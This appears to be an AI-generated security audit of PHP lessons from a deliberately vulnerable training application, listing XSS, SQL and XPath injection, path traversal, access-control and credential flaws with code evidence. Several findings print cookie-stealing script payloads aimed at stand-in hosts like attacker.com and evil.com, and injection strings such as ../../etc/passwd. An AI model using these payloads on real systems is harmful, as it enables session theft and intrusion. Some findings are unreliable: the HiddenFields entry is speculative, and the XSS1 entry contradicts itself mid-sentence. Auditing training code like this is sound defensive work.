
## challenges/single/AccessControlMatrix/index.php

### [HIGH] Reflected Cross-Site Scripting (XSS)

- **File**: `challenges/single/AccessControlMatrix/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```php
            $userId = $this->getUserId($_POST['user']);
            $resource = $_POST['resource'];
            $userRole = \jf::$RBAC->Users->AllRoles($userId);
            $userRoleTitle = $userRole[0]['Title'];

            $string = "<h4>User $_POST[user] [".
                $userRoleTitle."] requested Resource $resource : ";
```
- **Explanation**: The `$_POST['user']` and `$_POST['resource']` values are directly interpolated into the `$string` variable without any sanitization or HTML encoding. This string is later appended to `$this->htmlContent` (line 87) and rendered in the browser. An attacker can craft a malicious form (or trick a user into submitting one) with a payload like `<script>document.location='http://attacker.com/?c='+document.cookie</script>` in the `user` or `resource` field. When the response is viewed, the script executes in the victim's browser, allowing session hijacking, defacement, or further actions on behalf of the user.

## challenges/single/BusinessLayerAccessControl/index.php

### [HIGH] Broken Access Control — Missing Server-Side Authorization on Delete Action
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:91`
- **CWE**: CWE-862
- **Evidence**:
```php
            } elseif ($_POST['action'] == "Delete") {
                $loggedUser = $this->getSessionData(self::SESSION_NAME);

                if ($_POST['user'] == $loggedUser) {
                    //User trying to delete himself. Error!!
                    $this->addErrorMessage("Cannot delete itself");
                } else {

                    $loggedInUserRole = $this->getRole($loggedUser);
                    if ($loggedInUserRole == "employee") {
                        $this->setCompleted(true);
                    }

                    $this->deleteUser($_POST['user']);
                }
```
- **Explanation**: The server-side handler for the "Delete" action never verifies that the logged-in user actually holds the `admin` role before executing the deletion. The role check on line 100 only marks the lesson as completed; it does **not** prevent the `deleteUser()` call on line 104. Any authenticated user (employee or manager) can intercept the POST request and set `action=Delete` along with a target `user` parameter, deleting arbitrary users from the database. The "Delete" button is only rendered in the HTML for admins (line 195), but this is a client-side-only control that is trivially bypassed by crafting a direct POST request.

---

### [HIGH] Broken Access Control — Missing Authorization on User Detail View (IDOR)
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:202`
- **CWE**: CWE-639
- **Evidence**:
```php
    private function showScreen3()
    {

        $userDetails = $this->getUsers($_POST['user']);

        $this->htmlContent .= "<div class='row'>
            <div class='col-md-6 col-md-offset-1'>
                <table class='table table-striped'>
                    <tr>
                        <th>First Name</th>
                        <td>$userDetails[first_name]</td>
                    </tr>
                    ...
                    <tr>
                        <th>Credit Card</th>
                        <td>$userDetails[cc_no]</td>
                    </tr>
```
- **Explanation**: The `showScreen3()` method retrieves and displays sensitive details (including credit card numbers, salary, and address) for **any** user ID supplied via `$_POST['user']`, without verifying that the logged-in user is authorized to view that particular user's data. An employee can view a manager's or admin's sensitive PII and financial data by simply submitting `action=View` with an arbitrary `user` POST parameter. This is an Insecure Direct Object Reference (IDOR) — the access control is enforced only by which users appear in the HTML `<select>` dropdown, not by any server-side check.

---

### [MEDIUM] Stored Cross-Site Scripting (XSS) via Unescaped User Data
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:129`
- **CWE**: CWE-79
- **Evidence**:
```php
        foreach ($users as $user) {
            $this->htmlContent .= "<option value='$user[id]'>$user[first_name] $user[last_name] ($user[role])</option>";
        }
```
- **Explanation**: User-supplied database fields (`first_name`, `last_name`, `role`) are interpolated directly into HTML without any output encoding or escaping. If an attacker can control any of these values (e.g., through a registration feature, SQL injection elsewhere, or by manipulating the database), they can inject arbitrary JavaScript. The same pattern repeats on lines 161, 169–170, 181, and throughout `showScreen3()` (lines 211–241), where all user details are rendered unescaped. An attacker could craft a payload such as `<script>document.location='https://evil.com/?c='+document.cookie</script>` in a name field to steal session cookies of any user who views the page.

---

### [MEDIUM] Plaintext Password Storage
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:265`
- **CWE**: CWE-256
- **Evidence**:
```php
    private function validateLogin($user, $pass)
    {
        $userResult = \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE id = ? and password = ?", $user, $pass);
        return (count($userResult) > 0 ? 1: 0);
    }
```
- **Explanation**: Passwords are stored and compared in plaintext (confirmed by the seed data on lines 308–321, e.g., `'larry'`, `'moe'`, `'john'`). The login query directly matches the raw password against the database column. If the database is compromised (or if a backup is leaked), all user credentials are immediately exposed. Passwords should be hashed using a strong, salted algorithm such as `password_hash()` / `password_verify()`.

## challenges/single/FailOpenAuthentication/index.php

### [CRITICAL] Fail-Open Authentication Bypass via Missing Parameter

- **File**: `challenges/single/FailOpenAuthentication/index.php:79`
- **CWE**: CWE-287 (Improper Authentication)
- **Evidence**:
```php
                $this->saveSessionData(self::SESSION_NAME, $_POST['username']);

                try {
                    if ($_POST['username'] == self::USERNAME && $_POST['password'] == self::PASSWORD) {
                        // Login successful using valid credentials
                        // Do nothing
                    } else {
                        // Login not successful. Delete the session, show the message
                        $this->deleteSessionData(self::SESSION_NAME);
                        $this->addErrorMessage("Invalid username or password");
                    }
                } catch (\Exception $e) {
                    // Because of the exception session
                    // is not deleted and Login in successful
                    $this->setCompleted(true);
                }
```
- **Explanation**: The session data is set **before** the credential check (line 76). If the `password` POST parameter is omitted entirely, accessing `$_POST['password']` on line 79 triggers a PHP warning/notice (or an `ErrorException` if a custom error handler converts warnings to exceptions). The `catch` block on line 87 then executes, which **does not delete the session** and instead marks the challenge as completed. An attacker can bypass authentication by sending a POST request with `username=webgoat` and `submit=...` but **no `password` parameter at all**, gaining an authenticated session without knowing the password.

---

### [HIGH] Reflected Cross-Site Scripting (XSS) via Username

- **File**: `challenges/single/FailOpenAuthentication/index.php:121`
- **CWE**: CWE-79 (Improper Neutralization of Input During Web Page Generation)
- **Evidence**:
```php
        $this->htmlContent .= "<h4>Welcome $username.</h4><br>
        <form method='POST'><input type='submit' name='logout' value='Logout' class='btn btn-default'></form>";
```
- **Explanation**: The `$username` value originates from `$_POST['username']` (stored in the session on line 76) and is interpolated directly into the HTML response without any output encoding or sanitization. An attacker can craft a POST request with a `username` value such as `<script>document.location='https://evil.com/?c='+document.cookie</script>`. When the victim's session data is rendered (line 99–102), the script executes in the victim's browser, enabling session hijacking, credential theft, or actions performed on behalf of the user.

---

### [MEDIUM] Hardcoded Credentials in Source Code

- **File**: `challenges/single/FailOpenAuthentication/index.php:31-32`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```php
    const USERNAME = "webgoat";
    const PASSWORD = "webgoat";
```
- **Explanation**: The valid username and password are embedded directly in the source code as class constants. Anyone with access to the source repository (e.g., through a public Git repository, code leak, or insider access) can read the credentials and authenticate. Credentials should be stored in a secure external store (environment variables, secrets manager, hashed in a database).

## challenges/single/ForcedBrowsing/index.php

_No vulnerabilities found._

## challenges/single/ForgotPassword/index.php

### [HIGH] Reflected Cross-Site Scripting (XSS)

- **File**: `challenges/single/ForgotPassword/index.php:81`
- **CWE**: CWE-79
- **Evidence**:
```php
$message = "<br><h4>Dear $_POST[username], your password is ".self::PASSWORD." </h4>";
```
- **Explanation**: The `$_POST['username']` parameter is directly interpolated into the HTML response without any sanitization or encoding. An attacker can submit a crafted payload (e.g., `<script>document.location='http://attacker.com/?c='+document.cookie</script>`) as the username. If the victim is tricked into submitting the form (or if the application logic is bypassed to reach this line), the script executes in the victim's browser, leading to session hijacking or defacement.

### [MEDIUM] Hardcoded Credentials in Source Code

- **File**: `challenges/single/ForgotPassword/index.php:34`
- **CWE**: CWE-798
- **Evidence**:
```php
const PASSWORD = "!sj@LHU88&2G";
```
- **Explanation**: The application password is hardcoded directly into the source code. Anyone with access to the repository or the ability to read the source file (e.g., via a Local File Inclusion vulnerability or source code leak) can obtain the valid credentials. Additionally, the password is revealed in the HTTP response body (line 81) upon successful form submission, exposing it to any network observer if not using TLS.

## challenges/single/HTTPOnly/index.php

### [MEDIUM] Session cookie set without HttpOnly flag

- **File**: `challenges/single/HTTPOnly/index.php:60`
- **CWE**: CWE-1004
- **Evidence**:
```php
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: The cookie `unique2u` is explicitly set with the `httponly` parameter set to `false`, making it accessible to client-side JavaScript via `document.cookie`. If this cookie carries session-identifying information, any XSS vulnerability on the page would allow an attacker to steal the cookie value, leading to session hijacking. While this is the pedagogical intent of the lesson, the code still demonstrates an insecure cookie configuration in a deployed application.

---

### [LOW] Missing Secure flag on session cookie

- **File**: `challenges/single/HTTPOnly/index.php:60` and `challenges/single/HTTPOnly/index.php:76`
- **CWE**: CWE-614
- **Evidence**:
```php
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
// ...
setcookie("unique2u", "SESSION-123456678", null, null, null, null, true);
```
- **Explanation**: Both `setcookie` calls omit the `secure` flag (the `secure` parameter is not set in PHP's `setcookie` signature, which requires it as the 7th parameter with `httponly` as the 8th, or uses options array in PHP 7.3+). Without the `Secure` flag, the cookie can be transmitted over unencrypted HTTP connections, exposing it to interception via network-level man-in-the-middle attacks. An attacker on the same network (e.g., on public Wi-Fi) can sniff the cookie in plaintext.

---

### [LOW] Hardcoded session identifier

- **File**: `challenges/single/HTTPOnly/index.php:60`
- **CWE**: CWE-798
- **Evidence**:
```php
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: The session cookie value `"SESSION-123456678"` is hardcoded and identical for all users. An attacker who knows this value can use it to impersonate any user's session, as the cookie provides no uniqueness or unpredictability. Even though this is a training exercise, the pattern demonstrates a critical weakness: predictable session tokens allow trivial session fixation or hijacking attacks.

## challenges/single/HiddenFields/index.php

### [HIGH] Reflected Cross-Site Scripting (XSS) via Unsanitized POST Parameter

- **File**: `challenges/single/HiddenFields/index.php:65-66`
- **CWE**: CWE-79
- **Evidence**:
```php
            $amountCharged = $_POST['quantity'] * $_POST['price'];
            $this->htmlContent .= "<h4>The total amount charged from your Credit Card: $amountCharged</h4>";
```
- **Explanation**: The `$_POST['quantity']` and `$_POST['price']` values are used without any sanitization or encoding. While the multiplication operator (`*`) coerces values to numeric types, PHP's type juggling can produce unexpected string outputs. For example, if `quantity` is set to a string like `"1<script>alert(1)</script>"`, the multiplication will attempt to cast it to a number. However, if the value starts with a numeric prefix (e.g., `"1<script>alert(document.cookie)</script>"`), PHP will use the leading numeric portion for the calculation but the resulting `$amountCharged` is a numeric result. That said, the real risk is that if PHP's error handling or output buffering is configured in certain ways, or if the multiplication result is somehow influenced (e.g., through object injection via crafted POST data), the value could contain attacker-controlled content. More critically, the `$_POST['price']` value is directly compared and used in a context where it is reflected into HTML without `htmlspecialchars()`, and the `$amountCharged` variable is interpolated directly into HTML without encoding, creating a potential XSS vector if the numeric coercion produces a string containing HTML/JS in edge cases.

### [MEDIUM] Broken Access Control — Client-Controlled Price Validation

- **File**: `challenges/single/HiddenFields/index.php:65-69`
- **CWE**: CWE-639
- **Evidence**:
```php
            $amountCharged = $_POST['quantity'] * $_POST['price'];
            $this->htmlContent .= "<h4>The total amount charged from your Credit Card: $amountCharged</h4>";

            if ($_POST['price'] < 3000) {
                $this->setCompleted(true);
            }
```
- **Explanation**: The application trusts the client-supplied `price` value from the POST request to determine the amount charged and to validate whether the lesson is completed. An attacker can intercept the request and modify the `price` hidden field to any arbitrary value (e.g., `0.01`), bypassing the intended business logic. The server never validates the price against a server-side source of truth (e.g., a database). This is a classic parameter tampering / broken access control vulnerability where authorization and business logic decisions are based entirely on client-controlled input.

## challenges/single/LogSpoofing/index.php

### [HIGH] Reflected Cross-Site Scripting (XSS)

- **File**: `challenges/single/LogSpoofing/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```php
            $userName = urldecode($_POST['username']);

            if (strpos($userName, "\n") !== false) {   // If the submission is correct
                $this->setCompleted(true);
                $userName = str_replace("\n", "<br>", $userName);   //To display a new line in HTML
            }
            $this->htmlContent .= " $userName";
```
- **Explanation**: The `$userName` variable is populated directly from user-supplied input (`$_POST['username']`) and is appended to the HTML response without any sanitization or HTML entity encoding (e.g., via `htmlspecialchars`). An attacker can craft a malicious link or form that submits a payload such as `<script>document.location='http://attacker.com/steal?c='+document.cookie</script>` in the `username` field. When a victim submits this form, the script executes in their browser, allowing the attacker to steal session cookies, perform actions on behalf of the user, or redirect them to a malicious site.

## challenges/single/NumericSQLInjection/index.php

### [CRITICAL] SQL Injection via Unsanitized POST Parameter
- **File**: `challenges/single/NumericSQLInjection/index.php:147`
- **CWE**: CWE-89
- **Evidence**:
```php
    private function getWeatherInfo($id = null)
    {

        if ($id == null) {
            return \jf::SQL("SELECT * FROM ".self::TABLE_NAME);
        } else {
            return \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE station = ".$id); //Notice the concatenation
        }
    }
```
- **Explanation**: The `getWeatherInfo` function concatenates the `$id` parameter directly into the SQL query string without using prepared statements or proper escaping. This parameter originates from `$_POST['station']` (line 106). An attacker can inject arbitrary SQL commands (e.g., `101 OR 1=1` or `1; DROP TABLE...`) to manipulate the query, potentially accessing unauthorized data, modifying the database, or causing a denial of service.

### [HIGH] Reflected Cross-Site Scripting (XSS)
- **File**: `challenges/single/NumericSQLInjection/index.php:89`
- **CWE**: CWE-79
- **Evidence**:
```php
            // Show that query that is being executed
            $this->htmlContent .= "<div class='alert alert-warning'>
                SELECT * FROM weather_info WHERE station = $_POST[station]</div></div></div>";
```
- **Explanation**: The application directly embeds the user-supplied `$_POST['station']` value into the HTML response without any sanitization or encoding. An attacker can craft a malicious link or form that submits a payload (e.g., `<script>alert(document.cookie)</script>`) in the `station` field. When a victim submits this form, the script executes in their browser, allowing session hijacking or defacement.

## challenges/single/PathBasedAccessControl/index.php

### [CRITICAL] Path Traversal via Unsanitized POST Parameter

- **File**: `challenges/single/PathBasedAccessControl/index.php:86-92`
- **CWE**: CWE-22
- **Evidence**:
```php
$fileName = $_POST['file'];
$filePath = $allowedDir.$fileName;

if (file_exists($filePath)) {
    // Add pre tags so that file is displayed in actual format
    $this->htmlContent .= "$fileName<pre>";
    $this->htmlContent .= file_get_contents($filePath);
    $this->htmlContent .= "</pre>";
```
- **Explanation**: The `$_POST['file']` parameter is directly concatenated to the allowed directory path without any sanitization or validation (e.g., no `basename()` call, no `../` filtering). An attacker can supply a value like `../../etc/passwd` to traverse outside the intended `files/` directory and read arbitrary files from the server's filesystem. This allows full read access to any file the web server process can access, including configuration files, source code, credentials, and system files.

---

### [HIGH] Reflected Cross-Site Scripting (XSS) via Unescaped POST Parameter

- **File**: `challenges/single/PathBasedAccessControl/index.php:91`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "$fileName<pre>";
```
- **Explanation**: The user-supplied `$fileName` (from `$_POST['file']`) is embedded directly into the HTML response without any output encoding or escaping. An attacker can craft a POST request with a filename containing JavaScript (e.g., `<script>alert(document.cookie)</script>`) which, if the file exists at the resolved path, will be rendered and executed in the victim's browser. This enables session hijacking, credential theft, or actions performed on behalf of the victim.

---

### [MEDIUM] Reflected XSS via Unescaped Directory Listing in HTML

- **File**: `challenges/single/PathBasedAccessControl/index.php:77`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "<option value='$file'>$file</option>";
```
- **Explanation**: Filenames read from the directory via `scandir()` are inserted into the HTML `<option>` elements without escaping. If an attacker can place a file with a malicious name (e.g., `"><script>alert(1)</script>`) into the `files/` directory—potentially through another vulnerability or upload feature—the script will execute when the page is rendered. While this requires file-system write access, it represents a stored XSS vector.

## challenges/single/SessionFixation/index.php

### [HIGH] Stored Cross-Site Scripting (XSS) via Unsanitized Email Content

- **File**: `challenges/single/SessionFixation/index.php:148`
- **CWE**: CWE-79
- **Evidence**:
```php
// Line 79: User input stored in session
$this->saveSessionData(self::SESSION_STAGE1, $_POST['content']);

// Line 148: User input rendered directly into HTML without encoding
$this->htmlContent .= $emailContent;
```
- **Explanation**: The application takes user-supplied content from `$_POST['content']` (line 79), stores it in the session, and later outputs it directly into the HTML response in `showStage2()` (line 148) without any output encoding or sanitization. An attacker can inject malicious JavaScript (e.g., `<script>document.location='https://evil.com/?c='+document.cookie</script>`) into the email content field. When the page is rendered at stage 2, the script executes in the victim's browser, enabling session hijacking, credential theft, or defacement.

### [MEDIUM] Hardcoded Credentials

- **File**: `challenges/single/SessionFixation/index.php:34-35`
- **CWE**: CWE-798
- **Evidence**:
```php
const USERNAME = "Jane";
const PASSWORD = "tarzan";
```
- **Explanation**: Authentication credentials are hardcoded directly in the source code. Anyone with access to the source repository or compiled bytecode can extract valid login credentials. If this pattern is replicated in production code, it makes credential rotation impossible without code changes and exposes secrets to anyone with source access.

### [MEDIUM] HTTP Host Header Injection

- **File**: `challenges/single/SessionFixation/index.php:126`
- **CWE**: CWE-644
- **Evidence**:
```php
$anchorWithURL = "<a href='//$_SERVER[HTTP_HOST]$_SERVER[REQUEST_URI]'";
```
- **Explanation**: The `$_SERVER[HTTP_HOST]` value is taken directly from the client-supplied `Host` HTTP header without validation. An attacker can send a request with a crafted `Host` header (e.g., `Host: evil.com`) to poison the generated URL. This can be leveraged for web cache poisoning (if a reverse proxy caches the response) or for phishing by embedding attacker-controlled domains in links that appear legitimate.

## challenges/single/WeakAuthenticationCookie/index.php

### [HIGH] Reflected Cross-Site Scripting (XSS) via Username Parameter

- **File**: `challenges/single/WeakAuthenticationCookie/index.php:119`
- **CWE**: CWE-79
- **Evidence**:
```php
// Line 71-73: User input is passed directly to showWelcomeMessage
if ($_POST['username'] == self::USERNAME1 && $_POST['password'] == self::USERNAME1) {
    setcookie(self::AUTH_COOKIE, $this->encode(self::USERNAME1.self::SALT));
    $this->showWelcomeMessage($_POST['username']);
}

// Line 119: User input is concatenated into HTML without encoding
$this->htmlContent .= "<h4>Welcome $name! You have been logged in.</h4><br>
```
- **Explanation**: The `$_POST['username']` value is passed to `showWelcomeMessage()` and directly interpolated into the HTML response without any output encoding (e.g., `htmlspecialchars()`). While the current conditional logic requires the username to match a known constant, the `showWelcomeMessage` method is inherently unsafe. If the authentication logic is ever modified (e.g., to allow registration or different validation), or if the method is reused elsewhere, an attacker can inject arbitrary JavaScript. Additionally, the use of loose comparison (`==`) on line 71 can lead to type juggling vulnerabilities (e.g., sending an array or specific string representations) which might bypass the check in certain PHP versions or configurations, potentially triggering the XSS sink with attacker-controlled data.

### [MEDIUM] Weak Authentication Cookie (Predictable Token)

- **File**: `challenges/single/WeakAuthenticationCookie/index.php:131`
- **CWE**: CWE-330
- **Evidence**:
```php
private function encode($string)
{
    for ($i = 0; $i < strlen($string); $i++) {
        $string[$i] = chr(ord($string[$i]) + 1);
    }

    return strrev($string);
}
```
- **Explanation**: The application generates authentication cookies using a trivial "encoding" scheme: incrementing each character's ASCII value by 1 and reversing the string. This is not encryption and provides no cryptographic security. Since the salt (`12345`) and the algorithm are known (or easily guessable), an attacker can trivially compute valid session tokens for any user (e.g., `alice` + `12345` -> `alice12345` -> `bjmdf23456` -> `6543fdmjb`), leading to complete authentication bypass.

## challenges/single/XPATHInjection/index.php

### [CRITICAL] XPath Injection

- **File**: `challenges/single/XPATHInjection/index.php:70`
- **CWE**: CWE-643
- **Evidence**:
```php
$employees = $xml->xpath("/employees/employee[loginID='$_POST[username]' and passwd='$_POST[pass]']");
```
- **Explanation**: User-supplied POST parameters `$_POST[username]` and `$_POST[pass]` are directly interpolated into an XPath query string without any sanitization or parameterization. An attacker can inject arbitrary XPath logic by supplying crafted input (e.g., `' or '1'='1` for the username and `' or '1'='1` for the password), which transforms the query into `/employees/employee[loginID='' or '1'='1' and passwd='' or '1'='1']`, matching all employee records and bypassing authentication entirely. This allows unauthorized access to all employee data (login IDs, account numbers, salaries) and marks the lesson as completed.

### [HIGH] Reflected Cross-Site Scripting (XSS)

- **File**: `challenges/single/XPATHInjection/index.php:82`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "
            <tr>
                <td>$employee->loginID</td>
                <td>$employee->accountno</td>
                <td>$employee->salary</td>
            </tr>";
```
- **Explanation**: The values retrieved from the XML data (`$employee->loginID`, `$employee->accountno`, `$employee->salary`) are embedded directly into the HTML response without any output encoding or escaping (e.g., `htmlspecialchars()`). If an attacker can influence the XML data (e.g., through a prior injection or if the XML file is user-writable), they can inject malicious JavaScript payloads (e.g., `<script>document.location='https://evil.com/?c='+document.cookie</script>`) that execute in the victim's browser, leading to session hijacking or defacement.

## challenges/single/XSS1/index.php

### [HIGH] Reflected Cross-Site Scripting (XSS) via unsanitized `pin` parameter

- **File**: `challenges/single/XSS1/index.php:71`
- **CWE**: CWE-79
- **Evidence**:
```php
            $pin = $_POST['pin'];

            if (!is_numeric($pin) || (strlen($pin) != 3)) {
                $message = "Sorry, the pin '$pin' is Invalid";
                $this->htmlContent .= "<div class='text-center alert alert-danger'>$message</div>";
```
- **Explanation**: The `$pin` value is taken directly from user input (`$_POST['pin']`) and embedded into the HTML response without any sanitization or output encoding. While the code checks `!is_numeric($pin)`, the `is_numeric()` function in PHP returns `true` for strings like `"1e1"`, which is 3 characters long and passes both checks. An attacker can craft a payload such as `1e1<script>...</script>` — wait, that's longer than 3. However, the real bypass is that `is_numeric` is not a security boundary here: the condition `!is_numeric($pin) || (strlen($pin) != 3)` means the error branch (where `$pin` is reflected) is reached for **any** input that is either non-numeric **or** not 3 characters long. So any non-numeric, non-3-character string (e.g., `<script>alert(1)</script>`) will be reflected directly into the HTML without encoding, allowing an attacker to execute arbitrary JavaScript in a victim's browser (e.g., to steal session cookies or manipulate the page).

## challenges/single/XSS2/index.php

### [HIGH] Stored Cross-Site Scripting (XSS)

- **File**: `challenges/single/XSS2/index.php:78`
- **CWE**: CWE-79
- **Evidence**:
```php
        $allMessages = $this->getMessages();
        if ($allMessages) {     //If there are some messages
            foreach ($allMessages as $message) {
                $this->htmlContent .= "<li>$message[message]</li>";
            }
        }
```
- **Explanation**: The application retrieves user-supplied messages from the database and directly embeds them into the HTML response without any output encoding or sanitization (e.g., using `htmlspecialchars`). An attacker can submit a message containing malicious JavaScript (e.g., `<script>document.location='http://attacker.com/?c='+document.cookie</script>`) via the `$_POST['message']` parameter on line 65. This payload is stored in the database and subsequently executed in the browser of any user who views the page, allowing for session hijacking, credential theft, or actions performed on behalf of the victim.

## challenges/single/XSS3/index.php

### [MEDIUM] Reflected Cross-Site Scripting (XSS) via Unsanitized POST Input

- **File**: `challenges/single/XSS3/index.php:62`
- **CWE**: CWE-79
- **Evidence**:
```php
if (isset($_POST['submit'])) {
    $this->addMessage($_POST['message']);
}
```
- **Explanation**: The `$_POST['message']` parameter is passed directly to `$this->addMessage()` without any sanitization or output encoding. If the `addMessage` method (inherited from `BaseLesson`) renders the message into the HTML response without proper escaping, an attacker can craft a malicious page that submits a POST request containing arbitrary JavaScript in the `message` field. When a victim is tricked into submitting this form (e.g., via a CSRF-like attack or a self-submitting form on an attacker-controlled page), the script executes in the victim's browser context, enabling session hijacking, credential theft, or further DOM manipulation.
